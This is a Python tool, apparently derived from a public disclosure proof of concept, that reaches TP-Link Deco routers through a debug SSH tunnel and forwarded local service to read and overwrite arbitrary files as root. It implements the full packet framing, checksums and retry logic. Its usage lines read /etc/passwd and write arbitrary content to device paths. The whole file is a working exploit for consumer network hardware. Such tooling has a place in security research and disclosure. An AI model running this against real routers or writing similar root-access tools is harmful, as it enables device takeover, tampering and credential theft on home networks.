"""Root file read/write over the Deco debug SSH tunnel (TMPv2).

Path: SSH :20001 (username = SHA1(TP-Link email), password = TP-Link ID
password) -> direct-tcpip -> 127.0.0.1:20002 -> opcode 0xC456 / 0x00F0.

Framing follows the public deco-filepush-disclosure PoC; this client is
self-contained and only does what is asked on the command line.

Vendor error codes: the BUSINESS header's reserved2 field carries a
tmpsvr-level error code in responses (0 = success). Observed live
2026-12-06: code 12 (ENOMEM) on mesh-hub nodes under memory pressure —
tmpsvr refuses file pushes (and, as the node degrades, reads) while the
forwarding plane keeps running. The client parses the code, retries a
bounded number of times (transient pressure clears) and then fails with
the code in the message instead of a protocol-level rejection.

Env: DECO_EMAIL, DECO_PASSWORD, optional DECO_HOST (default 192.168.68.1),
     DECO_PORT (20001), DECO_HOSTKEY (pinned key; required unless
     --allow-unknown-hostkey is given).

Usage:
  python deco_filepush.py --read /etc/passwd
  python deco_filepush.py --write /tmp/marker --content-file local.txt
  python deco_filepush.py --write /tmp/marker --content "text"
"""
import argparse
import hashlib
import json
import os
import socket
import struct
import sys
import time
import zlib

import paramiko

HOST = os.environ.get("DECO_HOST", "192.168.68.1")
PORT = int(os.environ.get("DECO_PORT", "20001"))
FORWARD_DEST = ("127.0.0.1", 20002)
FILE_PUSH = 0xC456
READ_FILE = 0x00F0
REQUEST_SECONDS = 20
MAX_RESPONSE = 4 * 1024 * 1024

OUTER = struct.Struct("!BBBBHBBII")
BUSINESS = struct.Struct("!BBHBBHIII")
CHECKSUM_PLACEHOLDER = 0x5A6B7C8D


def tpacket(opcode, sequence, flag, payload=b"", total=None, payload_crc=None, offset=0):
    if flag not in (2, 3, 4, 5):
        raise ValueError("unsupported business flag")
    if not isinstance(payload, bytes) or len(payload) > 8156:
        raise ValueError("invalid payload")
    if total is None:
        total = len(payload)
    if payload_crc is None:
        payload_crc = zlib.crc32(payload)
    inner = BUSINESS.pack(1, 2, opcode, flag, 0, sequence, payload_crc, total, offset)
    outer = OUTER.pack(1, 1, 5, 0, len(inner) + len(payload), 0, 0, 0, CHECKSUM_PLACEHOLDER)
    frame = bytearray(outer + inner + payload)
    struct.pack_into("!I", frame, 12, zlib.crc32(frame))
    return bytes(frame)


def tpull(opcode, sequence, offset=0):
    return tpacket(opcode, sequence, 4, offset=offset)


def tparse(frame):
    if len(frame) < 36:
        raise ValueError("truncated frame")
    major, minor, typ, reserved, size, flags, error, _outer_seq, checksum = OUTER.unpack_from(frame)
    if (major, minor, typ, reserved, flags, error) != (1, 1, 5, 0, 0, 0):
        raise ValueError("unexpected outer header")
    if size != len(frame) - 16 or not 20 <= size <= 8176:
        raise ValueError("invalid frame length")
    checked = bytearray(frame)
    struct.pack_into("!I", checked, 12, CHECKSUM_PLACEHOLDER)
    if zlib.crc32(checked) != checksum:
        raise ValueError("frame CRC mismatch")
    version, subtype, opcode, flag, reserved2, sequence, payload_crc, total, offset = \
        BUSINESS.unpack_from(frame, 16)
    if (version, subtype) != (1, 2):
        raise ValueError("unexpected business header")
    # reserved2 = vendor error code (0 = success; 12 = ENOMEM observed on
    # memory-pressured hub nodes, 2026-12-06). Parsed, not rejected.
    return dict(opcode=opcode, flag=flag, sequence=sequence,
                error_code=reserved2,
                payload_crc=payload_crc, total=total, offset=offset,
                payload=frame[36:])


class VendorRefusal(Exception):
    """tmpsvr answered with a non-zero vendor error code."""

    def __init__(self, opcode, code):
        super().__init__("tmpsvr refused opcode 0x%04x: code %d"
                         % (opcode, code))
        self.opcode = opcode
        self.code = code


def send(chan, data, deadline):
    remaining = deadline - time.monotonic()
    if remaining <= 0:
        raise TimeoutError("deadline")
    chan.settimeout(remaining)
    chan.sendall(data)


def receive_exact(chan, n, deadline):
    buf = bytearray()
    while len(buf) < n:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            raise TimeoutError("deadline")
        chan.settimeout(remaining)
        chunk = chan.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("channel closed")
        buf.extend(chunk)
    return bytes(buf)


class Session:
    def __init__(self, channel):
        self.channel = channel
        self.sequence = 0

    def associate(self):
        deadline = time.monotonic() + REQUEST_SECONDS
        send(self.channel, bytes.fromhex("01010100"), deadline)
        if receive_exact(self.channel, 4, deadline) != bytes.fromhex("01010200"):
            raise ValueError("unexpected association reply")
        send(self.channel, bytes.fromhex("01010200"), deadline)
        token = self._exchange(1, b"")
        if len(token) != 32:
            raise ValueError("unexpected token length %d" % len(token))

    RETRY_BACKOFF = (0.4, 1.2)  # seconds between attempts on vendor refusal

    def _exchange_once(self, opcode, payload, deadline):
        self.sequence += 1
        sequence = self.sequence
        send(self.channel, tpacket(opcode, sequence, 2, payload), deadline)
        assembled = bytearray()
        while True:
            header = receive_exact(self.channel, 16, deadline)
            size = int.from_bytes(header[4:6], "big")
            if not 20 <= size <= 8176:
                raise ValueError("invalid frame size")
            reply = tparse(header + receive_exact(self.channel, size, deadline))
            if reply["opcode"] != opcode or reply["sequence"] != sequence:
                raise ValueError("response mismatch")
            if reply["flag"] == 3:
                time.sleep(0.05)
                send(self.channel, tpull(opcode, sequence, len(assembled)), deadline)
                continue
            if reply["flag"] != 5 or reply["offset"] != len(assembled):
                raise ValueError("unexpected fragment")
            if reply["error_code"]:
                raise VendorRefusal(opcode, reply["error_code"])
            if reply["total"] > MAX_RESPONSE:
                raise ValueError("response too large")
            assembled.extend(reply["payload"])
            if len(assembled) == reply["total"]:
                if zlib.crc32(assembled) != reply["payload_crc"]:
                    raise ValueError("payload CRC mismatch")
                return bytes(assembled)
            send(self.channel, tpull(opcode, sequence, len(assembled)), deadline)

    def _exchange(self, opcode, payload):
        # A vendor refusal (e.g. code 12 under transient memory pressure)
        # gets bounded retries with backoff; each attempt uses a fresh
        # sequence number. Protocol-level errors stay strict.
        deadline = time.monotonic() + REQUEST_SECONDS
        refusal = None
        attempts = 1 + len(self.RETRY_BACKOFF)
        for attempt in range(attempts):
            try:
                return self._exchange_once(opcode, payload, deadline)
            except VendorRefusal as exc:
                refusal = exc
                if attempt < attempts - 1:
                    time.sleep(self.RETRY_BACKOFF[attempt])
        raise ValueError("%s after %d attempts" % (refusal, attempts))

    def push_file(self, path, content):
        req = json.dumps({"params": {"file": path, "content": content}},
                         separators=(",", ":"))
        raw = self._exchange(FILE_PUSH, req.encode())
        return json.loads(raw.decode("latin-1"))

    def read_file(self, path):
        req = json.dumps({"params": {"file": path}}, separators=(",", ":"))
        raw = self._exchange(READ_FILE, req.encode()).decode("latin-1")
        resp = json.loads(raw)
        if resp.get("error_code") != 0:
            raise ValueError("read failed: %r" % resp)
        return resp["result"]["data"].encode("latin-1")


def hostkey_bytes(value):
    if not value:
        raise ValueError("DECO_HOSTKEY is not set")
    line = next(line.strip() for line in value.splitlines()
                if line.strip() and not line.lstrip().startswith("#"))
    fields = line.split()
    encoded = fields[1] if len(fields) >= 2 and fields[0].startswith("ssh-") else fields[-1]
    import base64
    return base64.b64decode(encoded)


def connect(email, password, allow_unknown):
    sock = socket.create_connection((HOST, PORT), timeout=8)
    transport = paramiko.Transport(sock)
    transport.start_client(timeout=8)
    expected = None if allow_unknown else hostkey_bytes(os.environ.get("DECO_HOSTKEY", ""))
    if expected is not None:
        import hmac
        if not hmac.compare_digest(transport.get_remote_server_key().asbytes(), expected):
            raise ValueError("host key mismatch")
    username = hashlib.sha1(email.encode()).hexdigest()
    transport.auth_timeout = 10
    transport.auth_password(username, password, fallback=False)
    channel = transport.open_channel("direct-tcpip", FORWARD_DEST, ("127.0.0.1", 0), timeout=8)
    return transport, channel


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--read")
    ap.add_argument("--write")
    ap.add_argument("--content")
    ap.add_argument("--content-file")
    ap.add_argument("--allow-unknown-hostkey", action="store_true")
    args = ap.parse_args()
    if bool(args.read) == bool(args.write):
        ap.error("exactly one of --read or --write is required")
    email = os.environ.get("DECO_EMAIL", "")
    password = os.environ.get("DECO_PASSWORD", "")
    if not email or not password:
        ap.error("DECO_EMAIL and DECO_PASSWORD must be set")
    transport = None
    try:
        transport, channel = connect(email, password, args.allow_unknown_hostkey)
        session = Session(channel)
        session.associate()
        if args.read:
            sys.stdout.buffer.write(session.read_file(args.read))
        else:
            if args.content_file:
                content = open(args.content_file, encoding="utf-8").read()
            elif args.content is not None:
                content = args.content
            else:
                ap.error("--write needs --content or --content-file")
            print(json.dumps(session.push_file(args.write, content)))
    finally:
        if transport is not None:
            transport.close()


if __name__ == "__main__":
    main()
